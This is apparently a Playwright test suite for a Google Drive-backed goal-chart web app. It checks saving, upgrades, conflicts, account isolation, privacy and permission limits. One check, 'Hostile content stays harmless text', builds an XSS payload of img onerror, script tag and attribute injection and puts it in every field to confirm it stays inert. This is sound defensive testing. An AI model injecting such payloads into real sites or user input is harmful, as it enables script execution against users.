#!/usr/bin/env python3
"""Automated checks for the Harada chart.

    python tests/run_tests.py --new . --live ../harada-2027

--new   folder with the version to check
--live  folder with the version that users have now (used to test the upgrade)
--only  "all" (default) or "basic" (used when going back to an earlier version)

Everything runs in a real browser against a simulated Google Drive and a simulated
connection log. Nothing here can reach a real Drive, the real log or a real chart.
"""
import argparse, http.server, json, mimetypes, os, re, shutil, subprocess, sys, tempfile, threading, time, traceback
from urllib.parse import parse_qs, unquote, urlparse
from playwright.sync_api import sync_playwright

OLD_FILES = ['index.html', 'app.js', 'style.css', 'icon.png', 'config.js', 'privacy.html']      # versions without site-files.txt
SAMPLES = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'samples')
FAKE_LOG = 'https://script.google.com/macros/s/AKtest_1-2/exec'
GOOGLE = """window.google={accounts:{oauth2:{hasGrantedAllScopes:()=>true,initTokenClient:c=>{window.__asked={scope:c.scope,include:c.include_granted_scopes};return{requestAccessToken:()=>setTimeout(()=>c.callback({access_token:window.__who||'ann',expires_in:3600,scope:window.__scope||c.scope}),20)}}}}};"""
OWN_FILES = 'https://www.googleapis.com/auth/drive.file'     # the only permission this app may ever ask for
POLICY = {                                                   # the only places the page may load from or talk to
    'default-src': "'none'", 'script-src': "'self' https://accounts.google.com/gsi/client", 'style-src': "'self' 'unsafe-inline' https://accounts.google.com/gsi/style",
    'connect-src': 'https://www.googleapis.com/drive/v3/ https://www.googleapis.com/upload/drive/v3/ https://accounts.google.com/gsi/ https://script.google.com/macros/ https://script.google.com/a/macros/ https://script.googleusercontent.com',
    'frame-src': 'https://accounts.google.com', 'img-src': "'self' data:", 'base-uri': "'none'", 'form-action': "'none'", 'object-src': "'none'"}
ALLOWED_CALLS = [r'GET /drive/v3/about\?fields=user\(permissionId,emailAddress\)', r'GET /drive/v3/files\?q=.*appProperties.*harada2027(-test)?.*', r'GET /drive/v3/files/\w+\?(fields=headRevisionId,trashed|alt=media)',
    r'PATCH /drive/v3/files/\w+\?fields=id', r'POST /upload/drive/v3/files\?uploadType=multipart&.*', r'PATCH /upload/drive/v3/files/\w+\?uploadType=media&.*']
CORS = {'Access-Control-Allow-Origin': '*', 'Access-Control-Allow-Headers': '*', 'Access-Control-Allow-Methods': '*'}
WAIT = 12000
CHECKS = []

def check(title, basic=False):
    def add(fn):
        CHECKS.append((title, basic, fn))
        return fn
    return add

def sample(n):
    with open(os.path.join(SAMPLES, f'format-{n}.json'), encoding='utf-8') as f: return json.load(f)

def site_files(folder):
    return read(folder, 'site-files.txt').split() if os.path.isfile(os.path.join(folder, 'site-files.txt')) else OLD_FILES

def dutch(folder):
    """The Dutch texts, read from lang-nl.js."""
    r = subprocess.run(['node', '-e', 'global.window={};eval(require("fs").readFileSync(process.argv[1],"utf8"));console.log(JSON.stringify(window.HARADA_NL))', os.path.join(folder, 'lang-nl.js')], capture_output=True, text=True, check=True)
    return json.loads(r.stdout)

def read(folder, name):
    with open(os.path.join(folder, name), encoding='utf-8') as f: return f.read()

def version(folder):
    """The data format a version of the page writes."""
    m = re.search(r'const VER=(\d+)', read(folder, 'app.js'))
    return int(m[1]) if m else 0


class World:
    """One clean, simulated world per check: a web server, Google Drive for two people, and the connection log."""
    def __init__(self, browser, new, live):
        self.browser, self.new, self.live, self.folder = browser, new, live, new
        self.drive = {'ann': {}, 'bob': {}}
        self.count, self.fail, self.writes, self.log, self.errors, self.leaks = 0, None, [], [], [], []
        self.log_url, self.contexts, self.calls = '', [], []
        world = self
        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a): pass
            def do_GET(self):
                path = re.sub(r'^/harada-2027-test/', '/', urlparse(self.path).path)
                file = os.path.join(world.folder, path.lstrip('/'))
                if os.path.isdir(file):                          # like GitHub Pages: /nl goes to /nl/, and /nl/ shows nl/index.html
                    if not self.path.split('?')[0].endswith('/'): self.send_response(301); self.send_header('Location', urlparse(self.path).path + '/'); self.end_headers(); return
                    file = os.path.join(file, 'index.html')
                if not os.path.isfile(file): self.send_response(404); self.end_headers(); return
                with open(file, 'rb') as f: data = f.read()
                self.send_response(200); self.send_header('Content-Type', mimetypes.guess_type(file)[0] or 'text/plain')
                self.send_header('Cache-Control', 'no-store'); self.end_headers(); self.wfile.write(data)
        self.server = http.server.ThreadingHTTPServer(('127.0.0.1', 0), Handler)
        threading.Thread(target=self.server.serve_forever, daemon=True).start()
        self.origin = f'http://127.0.0.1:{self.server.server_port}'
        self.url, self.test_url = self.origin + '/index.html', self.origin + '/harada-2027-test/index.html'

    def close(self):
        for c in self.contexts:
            try: c.close()
            except Exception: pass
        self.server.shutdown(); self.server.server_close()

    # ---- simulated Google Drive
    def api(self, route):
        q = route.request; u = urlparse(q.url)
        if q.method == 'OPTIONS': return route.fulfill(status=204, headers=CORS)
        self.calls.append(f'{q.method} {unquote(u.path)}?{unquote(u.query)}')
        if self.fail == 'offline': return route.abort()
        if self.fail: return route.fulfill(status=self.fail, headers=CORS, json={'error': {'message': 'simulated'}})
        who = q.headers['authorization'].split()[1]; d = self.drive[who]
        ok = lambda j: route.fulfill(headers=CORS, json=j)
        if u.path.endswith('/about'): return ok({'user': {'permissionId': 'id-' + who, 'emailAddress': who + '@example.com'}})
        if q.method == 'POST':
            parts = q.post_data.split('--' + q.headers['content-type'].split('boundary=')[1])
            m = json.loads(parts[1].split('\r\n\r\n', 1)[1]); self.count += 1; k = f'file{self.count}'
            d[k] = {'id': k, 'body': parts[2].split('\r\n\r\n', 1)[1].strip(), 'rev': f'r{self.count}', 'name': m['name'], 'description': m.get('description'), 'app': m['appProperties']['app'], 'trashed': False}
            self.writes.append(k); return ok({'id': k, 'headRevisionId': d[k]['rev']})
        i = u.path.split('/')[-1]
        if i == 'files':
            app = re.search(r"value='([^']+)'", parse_qs(u.query)['q'][0])[1]
            return ok({'files': [{a: f[a] for a in ('id', 'name', 'description') if f[a] is not None} for f in d.values() if f['app'] == app and not f['trashed']]})
        if i not in d: return route.fulfill(status=404, headers=CORS, json={'error': {'message': 'not found'}})
        if q.method == 'PATCH' and '/upload/' in u.path:
            self.count += 1; d[i].update(body=q.post_data, rev=f'r{self.count}'); self.writes.append(i)
            return ok({'id': i, 'headRevisionId': d[i]['rev']})
        if q.method == 'PATCH': d[i].update(json.loads(q.post_data)); return ok({'id': i})
        if 'alt' in parse_qs(u.query): return route.fulfill(headers=CORS, body=d[i]['body'])
        return ok({'headRevisionId': d[i]['rev'], 'trashed': d[i]['trashed']})

    def config(self, route):
        text = re.sub(r'^\s*(CLIENT_ID|LOG_URL):.*$', '', read(self.folder, 'config.js'), flags=re.M)
        text = text.replace('window.HARADA_CONFIG = {', 'window.HARADA_CONFIG = { CLIENT_ID: "1-test.apps.googleusercontent.com", LOG_URL: "%s",' % self.log_url, 1)
        route.fulfill(content_type='text/javascript', body=text)

    def device(self, who='ann', url=None, connect=True, **options):
        """A fresh browser on a new device."""
        options.setdefault('viewport', {'width': 1300, 'height': 1100})
        c = self.browser.new_context(**options); self.contexts.append(c)
        c.route(lambda u: not u.startswith(self.origin), lambda r: (self.leaks.append(r.request.url), r.abort()))
        c.route('https://accounts.google.com/**', lambda r: r.fulfill(content_type='text/javascript', body=GOOGLE))
        c.route('https://www.googleapis.com/**', self.api)
        c.route('https://script.google.com/**', lambda r: (self.log.append((r.request.url, json.loads(r.request.post_data))), r.fulfill(body='ok')))
        c.route('**/config.js', self.config)
        p = c.new_page(); p.set_default_timeout(WAIT)
        p.on('pageerror', lambda e: self.errors.append(str(e))); p.on('dialog', lambda d: d.accept())
        p.goto(url or self.url)
        if connect: self.connect(p, who)
        return p

    # ---- things a user does
    def connect(self, p, who='ann'):
        p.evaluate('w=>{window.__who=w}', who); p.click('[data-g="connect"]')
        p.wait_for_function("()=>/Saved in|first entry|Bewaard in|zodra je iets invult/.test(document.getElementById('hd-text').textContent)")
    def until(self, p, text, where='#hd-text'):
        p.wait_for_function("([q,s])=>(document.querySelector(q)||{textContent:''}).textContent.includes(s)", arg=[where, text])
    def saved(self, p): self.until(p, 'Saving'); self.until(p, 'Saved in')
    def load(self, p, data):
        p.click('#hm-imp'); p.fill('#hm-iota', data if isinstance(data, str) else json.dumps(data)); p.click('[data-a="load"]')
    def menu(self, p):
        if p.locator('#hd-pan').is_hidden(): p.click('#hd-menu')
    def new_chart(self, p, title):
        self.menu(p); p.fill('#hd-new', title); p.click('[data-m="new"]'); self.until(p, title, '#hd-title'); self.until(p, 'Saved in')
    def open_chart(self, p, title):
        self.menu(p); p.click(f'.hd-ch:text-is("{title}")'); self.until(p, title, '#hd-title'); self.until(p, 'Saved in')
    def wake(self, p): p.evaluate("()=>document.dispatchEvent(new Event('visibilitychange'))")
    # ---- what ended up in Drive
    def files(self, who='ann', app='harada2027'): return [f for f in self.drive[who].values() if f['app'] == app and not f['trashed']]
    def chart(self, who='ann', n=0): return json.loads(self.files(who)[n]['body'])


def content(d):
    """What a user typed, without the technical fields: must survive every upgrade."""
    return {'theme': d['theme'], 'pillars': [(p['name'], p['attentionPoint'], [(a['text'], a['scores']) for a in p['actions']]) for p in d['pillars']]}
def cell(p, pillar, action): return p.get_attribute(f'.hm-c[data-k="i"][data-p="{pillar}"][data-i="{action}"]', 'class').split()
def same(a, b, why=''): assert a == b, f'{why}\n  expected: {json.dumps(b)[:600]}\n  found:    {json.dumps(a)[:600]}'


# ===================================================== the files themselves
@check('All files are there and the code has no syntax errors', basic=True)
def files_ok(w):
    for f in site_files(w.new): assert re.fullmatch(r'([a-z0-9-]+/)*[a-z0-9-]+\.(html|js|css|png)', f) and os.path.isfile(os.path.join(w.new, f)), f'{f} is missing or not a website file'
    node = shutil.which('node')
    if node:
        for f in [x for x in site_files(w.new) if x.endswith('.js')]:
            r = subprocess.run([node, '--check', os.path.join(w.new, f)], capture_output=True, text=True)
            assert r.returncode == 0, f'{f}: {r.stderr[:500]}'

@check('Settings are filled in and valid', basic=True)
def config_ok(w):
    c = read(w.new, 'config.js')
    cid = re.search(r'CLIENT_ID:\s*"([^"]*)"', c); assert cid and re.fullmatch(r'\d+-\w+\.apps\.googleusercontent\.com', cid[1]), 'CLIENT_ID in config.js is empty or not valid'
    log = re.search(r'LOG_URL:\s*"([^"]*)"', c); assert log is None or log[1] == '' or re.fullmatch(r'https://script\.google\.com/(a/macros/[\w.-]+|macros)/s/[\w-]+/exec', log[1]), 'LOG_URL in config.js is not a valid address'
    assert 'client secret' not in re.sub(r'//.*', '', c).lower() and 'GOCSPX' not in c, 'config.js contains a client secret'
    if log and log[1]: assert 'connection log' in read(w.new, 'privacy.html'), 'The connection log is on, but the privacy page does not mention it'

@check('No personal chart or export is in the public files', basic=True)
def nothing_private(w):
    for root, dirs, names in os.walk(w.new):
        dirs[:] = [d for d in dirs if d not in ('.git', '.github', 'samples', 'report', '__pycache__')]
        for n in names:
            if not n.endswith(('.json', '.html', '.js', '.txt', '.md', '.zip')): continue
            assert not n.endswith('.zip'), f'{n}: a zip file does not belong here'
            with open(os.path.join(root, n), encoding='utf-8', errors='ignore') as f: t = f.read()
            assert not re.search(r'"actions"\s*:\s*\[\s*\{\s*"text"\s*:\s*"[^"]', t), f'{n} contains the content of a chart. Remove it: this repository is public.'

@check('Browsers will load the new files instead of old copies')
def cache_versions(w):
    for f in [x for x in site_files(w.new) if x in ('app.js', 'style.css') or x.startswith('lang-')]:
        v = [re.search(re.escape(f) + r'\?v=(\d+)', read(x, 'index.html')) for x in (w.new, w.live)]
        for page in ('nl/index.html', 'en/index.html'): assert f'../{f}?v={v[0] and v[0][1]}"' in read(w.new, page), f'{page} should use the same ?v= number for {f} as index.html'
        assert v[0], f'{f} has no ?v= number in index.html'
        if v[1] and read(w.new, f) != read(w.live, f): assert int(v[0][1]) > int(v[1][1]), f'{f} changed, so its ?v= number in index.html must be higher than {v[1][1]}'

# ===================================================== upgrade from the live version
@check('Upgrade: a chart from the live version keeps everything, also edits that were not saved yet', basic=True)
def upgrade(w):
    w.folder = w.live
    data = sample(4 if version(w.live) >= 4 else 3)
    a = w.device(connect=False); w.load(a, data); w.connect(a)
    b = w.device()
    a.click('#hm-s3 [data-v="Ahead"]'); w.saved(a)
    w.fail = 401; b.fill('#hm-t5', 'typed while signed out'); w.until(b, 'expired'); w.fail = None
    before = w.chart(); files = len(w.files())
    w.folder = w.new; writes = len(w.writes)
    a.reload(); w.until(a, 'Saved in')
    same(len(w.writes), writes, 'Opening the new version should not change the file')
    for i in range(8):
        a.click(f'.hm-chip[data-p="{i}"]')
        same([a.input_value(f'#hm-t{k}') for k in range(8)], [x['text'] for x in before['pillars'][i]['actions']], 'Actions on screen')
    a.fill('#hm-theme', before['theme'] + '!'); w.saved(a)
    want = content(before); want['theme'] += '!'
    same(content(w.chart()), want, 'Content after the upgrade')
    b.reload(); assert b.input_value('#hm-t5') == 'typed while signed out', 'The unsaved edit is gone'
    b.click('[data-g="connect"]'); w.until(b, 'two places'); b.click('[data-g="mine"]'); w.until(b, 'Saved in')
    assert w.chart()['pillars'][0]['actions'][5]['text'] == 'typed while signed out'
    same(len(w.files()), files, 'Number of files')

@check('Upgrade: someone who still has the old page open cannot damage a new chart', basic=True)
def outdated_page(w):
    a = w.device(connect=False); w.load(a, sample(version(w.new)) if os.path.isfile(os.path.join(SAMPLES, f'format-{version(w.new)}.json')) else sample(4)); w.connect(a)
    before = w.chart(); w.folder = w.live
    b = w.device(connect=False); b.evaluate("()=>{window.__who='ann'}"); b.click('[data-g="connect"]')
    b.wait_for_function("()=>/Saved in|newer version/.test(document.getElementById('hd-text').textContent)")
    if version(w.live) < version(w.new):
        w.until(b, 'newer version'); b.evaluate("()=>{const t=document.getElementById('hm-t0');t.value='old page';t.dispatchEvent(new Event('input',{bubbles:true}))}"); b.wait_for_timeout(2500)
        same(w.chart(), before, 'The old page changed the file')
    else:
        b.fill('#hm-theme', 'edited on the old page'); w.saved(b); after = w.chart()
        for d in (before, after): d.pop('updatedAt'); d.pop('theme'); d.pop('log', None)
        same(after, before, 'The data format changed: raise VER in app.js, or the old page removes new fields')

@check('Every older data format can still be imported')
def old_formats(w):
    for n in sorted(int(re.search(r'\d+', f)[0]) for f in os.listdir(SAMPLES) if f.startswith('format-')):
        s = sample(n); a = w.device(connect=False); w.load(a, s)
        for i in (0, 5): 
            a.click(f'.hm-chip[data-p="{i}"]')
            for k in range(8):
                t = s['pillars'][i]['actions'][k]['text']; assert a.input_value(f'#hm-t{k}').startswith(t) and bool(a.input_value(f'#hm-t{k}')) == bool(t), f'format {n}, pillar {i}, action {k}'
        assert a.input_value('#hm-theme') == s['theme']
        if n == 3: assert 'spot' in cell(a, 0, 1), 'The permanent star of format 3 should become a star of the month'

# ===================================================== saving
@check('Edits are saved by themselves and are still there after a reload', basic=True)
def autosave(w):
    a = w.device(); a.fill('#hm-t0', 'First goal'); w.saved(a)
    a.click('#hm-s0 [data-v="Ahead"]'); w.saved(a); c = w.chart()
    assert c['pillars'][0]['actions'][0]['text'] == 'First goal' and 'Ahead' in c['pillars'][0]['actions'][0]['scores'].values()
    assert 's-a' in cell(a, 0, 0); a.reload(); w.until(a, 'Saved in'); assert a.input_value('#hm-t0') == 'First goal' and len(w.files()) == 1

@check('Typing while the page is saving loses nothing')
def typing(w):
    a = w.device(); a.click('#hm-t0'); a.keyboard.type('a slowly typed goal while saving is going on', delay=90)
    w.until(a, 'Saved in'); a.wait_for_timeout(2500)
    assert w.chart()['pillars'][0]['actions'][0]['text'] == 'a slowly typed goal while saving is going on'

@check('A second device loads the chart and follows changes')
def second_device(w):
    a = w.device(); a.fill('#hm-t0', 'One'); w.saved(a); n = len(w.writes)
    b = w.device(); assert b.input_value('#hm-t0') == 'One' and len(w.writes) == n
    b.fill('#hm-t0', 'Two'); w.saved(b); w.wake(a); a.wait_for_function("()=>document.getElementById('hm-t0').value=='Two'")

@check('A chart changed in two places asks which version to keep')
def conflict(w):
    a = w.device(); a.fill('#hm-t0', 'Start'); w.saved(a); b = w.device()
    b.fill('#hm-t1', 'from B'); w.saved(b); a.fill('#hm-t2', 'from A'); w.until(a, 'two places')
    assert w.chart()['pillars'][0]['actions'][1]['text'] == 'from B'
    a.click('[data-g="mine"]'); w.until(a, 'Saved in'); c = w.chart()
    assert c['pillars'][0]['actions'][2]['text'] == 'from A' and any(x['b'] == 'from B' for x in c['log']), 'The log should still show what was replaced'
    a.fill('#hm-t3', 'A again'); w.saved(a); b.fill('#hm-t3', 'B again'); w.until(b, 'two places'); b.click('[data-g="theirs"]'); w.until(b, 'Saved in')
    assert b.input_value('#hm-t3') == 'A again'

@check('An expired sign-in or lost connection keeps all edits')
def interruptions(w):
    a = w.device(); a.fill('#hm-t0', 'Start'); w.saved(a)
    w.fail = 401; a.fill('#hm-t1', 'late'); w.until(a, 'expired'); w.fail = None
    a.reload(); assert a.input_value('#hm-t1') == 'late'; w.connect(a); w.until(a, 'Saved in'); assert w.chart()['pillars'][0]['actions'][1]['text'] == 'late'
    w.fail = 'offline'; a.fill('#hm-t2', 'offline'); w.until(a, 'No connection'); a.fill('#hm-t2', 'offline edit'); w.fail = None
    a.evaluate("()=>{dispatchEvent(new Event('online'))}"); w.until(a, 'Saved in'); assert w.chart()['pillars'][0]['actions'][2]['text'] == 'offline edit'

@check('A damaged or newer file in Drive is never overwritten')
def protected_files(w):
    a = w.device(); a.fill('#hm-t0', 'Start'); w.saved(a); f = w.files()[0]; good = dict(f)
    f.update(body='garbage', rev='x1'); a.fill('#hm-t1', 'keep me'); w.until(a, 'cannot be read'); assert f['body'] == 'garbage'
    f.update(good); a.click('[data-g="retry"]'); w.until(a, 'Saved in'); assert w.chart()['pillars'][0]['actions'][1]['text'] == 'keep me'
    d = w.chart(); d['version'] = 99; f.update(body=json.dumps(d), rev='x2'); a.fill('#hm-t2', 'old page'); w.until(a, 'newer version'); a.wait_for_timeout(2000); assert json.loads(f['body']) == d

@check('A file deleted in Drive can be saved again or removed')
def deleted_file(w):
    a = w.device(); a.fill('#hm-t0', 'Main'); w.saved(a); w.new_chart(a, 'Second'); a.fill('#hm-t0', 'Extra'); w.saved(a)
    w.files()[1]['trashed'] = True; a.fill('#hm-t1', 'after'); w.until(a, 'no longer in your Google Drive')
    a.click('[data-g="again"]'); w.until(a, 'Saved in'); assert [x['text'] for x in w.chart(n=1)['pillars'][0]['actions'][:2]] == ['Extra', 'after']
    w.files()[1]['trashed'] = True; w.wake(a); w.until(a, 'no longer'); a.click('[data-g="drop"]'); w.until(a, 'Saved in')
    assert a.input_value('#hm-t0') == 'Main' and len(w.files()) == 1

# ===================================================== several charts and accounts
@check('Several charts: create, switch, rename and delete')
def several_charts(w):
    a = w.device(); a.fill('#hm-t0', 'Main goal'); w.saved(a); main = w.chart()
    w.new_chart(a, 'Career'); assert a.input_value('#hm-t0') == '' and len(w.files()) == 2
    a.fill('#hm-t0', 'Portfolio'); w.open_chart(a, 'My chart')          # switch right after typing
    assert w.chart(n=1)['pillars'][0]['actions'][0]['text'] == 'Portfolio' and a.input_value('#hm-t0') == 'Main goal'
    same(w.chart(), main, 'The first chart changed while working in the second')
    w.open_chart(a, 'Career'); a.reload(); w.until(a, 'Saved in'); assert a.input_value('#hm-t0') == 'Portfolio', 'A reload should reopen the same chart'
    w.menu(a); a.fill('#hd-ren', 'Work & career'); a.click('[data-m="ren"]'); w.saved(a); a.wait_for_timeout(400)
    assert w.files()[1]['name'].endswith(' - Work & career.json') and w.chart(n=1)['title'] == 'Work & career'
    w.new_chart(a, 'Work & career'); assert a.inner_text('#hd-title') == 'Work & career (2)'
    w.menu(a); a.click('[data-m="del"]'); assert len(w.files()) == 3, 'One click should not delete'
    a.click('[data-m="del"]'); w.until(a, 'My chart', '#hd-title'); w.until(a, 'Saved in'); assert len(w.files()) == 2
    w.menu(a); w.fail = 'offline'; a.click('.hd-ch:text-is("Work & career")'); w.until(a, 'No connection'); assert a.input_value('#hm-t0') == 'Main goal'

@check('Two people on the same computer never see each other\'s charts')
def accounts(w):
    a = w.device('ann'); a.fill('#hm-t0', 'Ann goal'); w.saved(a); a.click('[data-g="out"]'); w.until(a, 'Connect your')
    assert a.input_value('#hm-t0') == '' and a.evaluate("()=>Object.keys(localStorage).filter(k=>k.includes('data:')).length") == 0
    w.connect(a, 'bob'); a.fill('#hm-t0', 'Bob goal'); w.saved(a)
    w.fail = 401; a.fill('#hm-t1', 'Bob unsaved'); w.until(a, 'expired'); w.fail = None; w.connect(a, 'ann'); w.until(a, 'ann@')
    assert a.input_value('#hm-t0') == 'Ann goal' and 'Bob' not in json.dumps([f['body'] for f in w.drive['ann'].values()])
    a.click('[data-g="out"]'); w.until(a, 'Connect your'); w.connect(a, 'bob'); w.until(a, 'Saved in'); assert w.chart('bob')['pillars'][0]['actions'][1]['text'] == 'Bob unsaved'
    assert 'Ann' not in json.dumps([f['body'] for f in w.drive['bob'].values()])

@check('Edits made before signing in are kept, as a separate chart if needed')
def before_login(w):
    a = w.device(connect=False); a.fill('#hm-t0', 'Before'); w.connect(a); w.until(a, 'Saved in'); assert w.chart()['pillars'][0]['actions'][0]['text'] == 'Before'
    b = w.device(connect=False); b.fill('#hm-t0', 'Other device'); w.connect(b); w.until(b, '(2)', '#hd-title'); w.until(b, 'Saved in')
    assert [w.chart(n=i)['pillars'][0]['actions'][0]['text'] for i in (0, 1)] == ['Before', 'Other device']

# ===================================================== stars, plans, log
@check('Action plan: any text is fine, reached or not is tracked per month')
def plans(w):
    a = w.device(); a.fill('#hm-t0', 'Run'); a.fill('#hm-t1', 'Swim'); a.select_option('#hm-month', '1'); a.click('#hm-star0')
    assert 'quantifiable' in a.inner_text('#hm-spot')
    a.click('#hm-spot [data-v="Not reached"]'); a.click('#hm-spot [data-v="Not reached"]')      # possible without a plan, and can be undone
    a.fill('#hm-plan', 'Just enjoy it, no pressure'); a.click('#hm-spot [data-v="Reached"]'); w.saved(a)
    same(w.chart()['pillars'][0]['stars'], {'2027-01': {'i': 0, 'plan': 'Just enjoy it, no pressure', 'done': 'Reached'}})
    a.fill('#hm-plan', ''); w.saved(a); assert w.chart()['pillars'][0]['stars']['2027-01']['done'] == 'Reached', 'Changing the text should not remove the result'
    a.fill('#hm-plan', 'Run 3x a week'); a.select_option('#hm-month', '2'); assert 'spot' not in cell(a, 0, 0)
    a.click('#hm-spot [data-a="keep"]'); assert 'spot' in cell(a, 0, 0) and a.input_value('#hm-plan') == ''
    a.fill('#hm-plan', '40 km'); a.click('#hm-star1'); assert 'Click the star again' in a.inner_text('#hm-s1'); a.click('#hm-star1'); w.saved(a)
    s = w.chart()['pillars'][0]['stars']; assert s['2027-02'] == {'i': 1, 'plan': '', 'done': ''} and s['2027-01']['plan'] == 'Run 3x a week'

@check('Tracker: shows and updates all plans, results and the track record')
def tracker(w):
    a = w.device(connect=False); w.load(a, sample(4)); w.connect(a); t = a.locator('#hm-trk')
    a.select_option('#hm-tmonth', '0'); assert a.input_value('#hm-month') == '0' and t.locator('.hm-tp li').count() == 3
    assert '3 reached, 3 not reached' in t.inner_text() and '1 of 2 reached' in t.inner_text() and t.locator('.hm-tr li').count() == 6
    a.fill('[data-plan="1"]', 'typed in the tracker'); a.click('#hm-trk [data-a="done"][data-p="1"][data-v="Not reached"]'); w.saved(a)
    same(w.chart()['pillars'][1]['stars']['2026-12'], {'i': 1, 'plan': 'typed in the tracker', 'done': 'Not reached'})
    assert '2 reached, 4 not reached' in t.inner_text()
    a.click('#hm-trk .hm-ts .no >> nth=0'); assert a.input_value('#hm-tmonth') == a.input_value('#hm-month') != ''
    a.select_option('#hm-tmonth', '3'); a.click('[data-a="keepall"]'); w.saved(a); assert [p['stars'].get('2027-03', {}).get('i') for p in w.chart()['pillars'][:4]] == [2, 2, 2, None]
    a.click('#hm-trk [data-a="open"][data-p="2"]'); assert a.input_value('#hm-name') == 'Kitchen'

@check('Change log records what changed, per chart')
def change_log(w):
    a = w.device(); a.fill('#hm-t0', 'a'); a.fill('#hm-t0', 'ab'); a.fill('#hm-t0', 'abc'); a.click('#hm-s0 [data-v="Behind"]'); a.click('#hm-s0 [data-v="Ahead"]'); w.saved(a)
    L = w.chart()['log']; assert len(L) == 2 and L[0]['b'] == 'abc' and L[1]['b'] == 'Ahead', L
    a.click('#hm-log summary'); a.wait_for_selector('#hm-logb li'); assert 'abc' in a.inner_text('#hm-logb')
    w.new_chart(a, 'Second'); assert [x['w'] for x in w.chart(n=1)['log']] == ['Chart created'] and w.chart()['log'] == L

@check('Export, import and reset')
def export_import(w):
    a = w.device(connect=False); w.load(a, sample(4)); w.connect(a); first = w.chart()
    with a.expect_download() as d: a.click('#hm-exp')
    text = open(d.value.path(), encoding='utf-8').read(); a.click('#hm-reset'); assert a.input_value('#hm-t0') != ''; a.click('#hm-reset'); w.saved(a)
    assert a.input_value('#hm-t0') == '' and w.chart()['log'][-1]['w'].startswith('Chart reset')
    w.load(a, text); w.saved(a); same(w.chart()['pillars'], first['pillars'], 'After export and import'); w.load(a, 'not a chart'); assert 'not chart data' in a.inner_text('#hm-iomsg')

# ===================================================== privacy and security
@check('Connection log: only email and number of charts, only to the right address, and people are told')
def connection_log(w):
    a = w.device(connect=False); assert 'email address' not in a.inner_text('body'); w.connect(a); a.fill('#hm-t0', 'Goal'); w.saved(a); assert w.log == []
    w.log_url = FAKE_LOG; b = w.device(connect=False); assert 'sees your email address' in b.inner_text('#hd-text') and 'not the content' in b.inner_text('#ft')
    w.connect(b); b.wait_for_timeout(400); same(w.log, [(FAKE_LOG, {'email': 'ann@example.com', 'charts': 1, 'site': 'live'})])
    b.reload(); w.until(b, 'Saved in'); b.wait_for_timeout(400); assert len(w.log) == 1; w.new_chart(b, 'Second'); b.wait_for_timeout(400); assert [x[1]['charts'] for x in w.log] == [1, 2]

@check('The test site and the live site never touch each other\'s charts')
def isolated(w):
    a = w.device(); a.fill('#hm-t0', 'Live goal'); w.saved(a); live = w.chart()
    a.goto(w.test_url); assert a.locator('.hd-test').count() == 1 and a.input_value('#hm-t0') == ''; w.connect(a); a.fill('#hm-t0', 'Test goal'); w.saved(a)
    assert len(w.files(app='harada2027-test')) == 1 and len(w.files()) == 1; same(w.chart(), live, 'The live chart changed')
    a.goto(w.url); w.until(a, 'Saved in'); assert a.input_value('#hm-t0') == 'Live goal' and a.locator('.hd-test').count() == 0

@check('Hostile content stays harmless text')
def hostile(w):
    X = '"><img src=x onerror="window.hacked=1"><script>window.hacked=1</script>' + "' onfocus='window.hacked=1"
    bad = {'version': 4, 'updatedAt': X, 'title': X, 'theme': X, 'log': [{'t': '2027-01-01T00:00:00Z', 'k': X, 'w': X, 'a': X, 'b': X}],
           'pillars': [{'name': X, 'attentionPoint': X, 'stars': {'2026-12': {'i': 0, 'plan': X, 'done': X}, '2027-01': {'i': 0, 'plan': X, 'done': 'Reached'}, X: X}, 'actions': [{'text': X, 'scores': {'2027-01': X, X: 'Ahead', '2027-02': 'Ahead'}} for _ in range(8)]} for _ in range(8)]}
    clean = lambda: a.evaluate('()=>window.hacked') is None and a.locator('#hm-app img, #hm-app script').count() == 0
    a = w.device(connect=False); w.load(a, bad); assert clean(); a.click('#hm-exp'); w.menu(a); a.fill('#hd-ren', X); a.click('[data-m="ren"]'); a.click('#hm-log summary')
    for m in ('0', '1', '2'):
        a.select_option('#hm-month', m)
        for i in range(8): a.click(f'.hm-chip[data-p="{i}"]'); assert clean(), f'Content became code: month {m}, pillar {i}'
    w.connect(a); assert clean(); w.files()[0]['description'] = X; w.new_chart(a, 'Other'); w.menu(a); a.wait_for_timeout(500)
    assert clean()

@check('Google access: the page only asks for its own files and refuses anything more')
def google_access(w):
    code = read(w.new, 'app.js')
    asked = set(re.findall(r'https://www\.googleapis\.com/auth/[\w./-]+', code)); assert asked == {OWN_FILES}, f'app.js mentions other Google permissions: {asked - {OWN_FILES}}'
    assert len(re.findall(r'initTokenClient\(', code)) == 1 and 'initCodeClient' not in code and 'gapi' not in code, 'There is a second way to sign in'
    a = w.device(); same(a.evaluate('()=>window.__asked'), {'scope': OWN_FILES, 'include': False}, 'What the page asks Google for')
    a.fill('#hm-t0', 'One'); w.saved(a); w.new_chart(a, 'Second'); a.fill('#hm-t0', 'Two'); w.saved(a); w.menu(a); a.fill('#hd-ren', 'Renamed'); a.click('[data-m="ren"]'); w.saved(a)
    w.open_chart(a, 'My chart'); w.menu(a); a.click('[data-m="del"]'); a.click('[data-m="del"]'); w.until(a, 'Renamed', '#hd-title'); a.wait_for_timeout(300)
    odd = [c for c in w.calls if not any(re.fullmatch(x, c) for x in ALLOWED_CALLS)]; assert w.calls and not odd, f'Unexpected request to Google: {odd[:3]}'
    b = w.device(connect=False); n = len(w.calls); b.evaluate("s=>{window.__scope=s}", OWN_FILES + ' https://www.googleapis.com/auth/drive'); b.click('[data-g="connect"]'); w.until(b, 'more access than it needs'); assert len(w.calls) == n, 'A pass with too much access was used'

@check('Signing out leaves nothing of the account in the browser')
def sign_out(w):
    w.log_url = FAKE_LOG; a = w.device(); a.fill('#hm-t0', 'Private goal'); w.saved(a); w.new_chart(a, 'Second'); a.click('[data-g="out"]'); w.until(a, 'Connect your')
    left = a.evaluate("()=>JSON.stringify([{...localStorage},{...sessionStorage}])"); assert not re.search(r'id-ann|ann@|Private|Second|token', left), left

@check('The pipeline only uses fixed, known building blocks')
def pipeline(w):
    folder = os.path.join(w.new, '.github', 'workflows')
    for f in os.listdir(folder) if os.path.isdir(folder) else []:
        t = read(folder, f)
        for use in re.findall(r'uses:\s*(\S+)', t): assert re.fullmatch(r'actions/[\w-]+@[0-9a-f]{40}', use), f'{f}: {use} is not a fixed version made by GitHub'
        assert 'pull_request' not in t and 'secrets.' not in t, f'{f}: must not run code of strangers or use secrets'
        assert 'site-files.txt' in t, f'{f}: is out of date, it does not use site-files.txt'
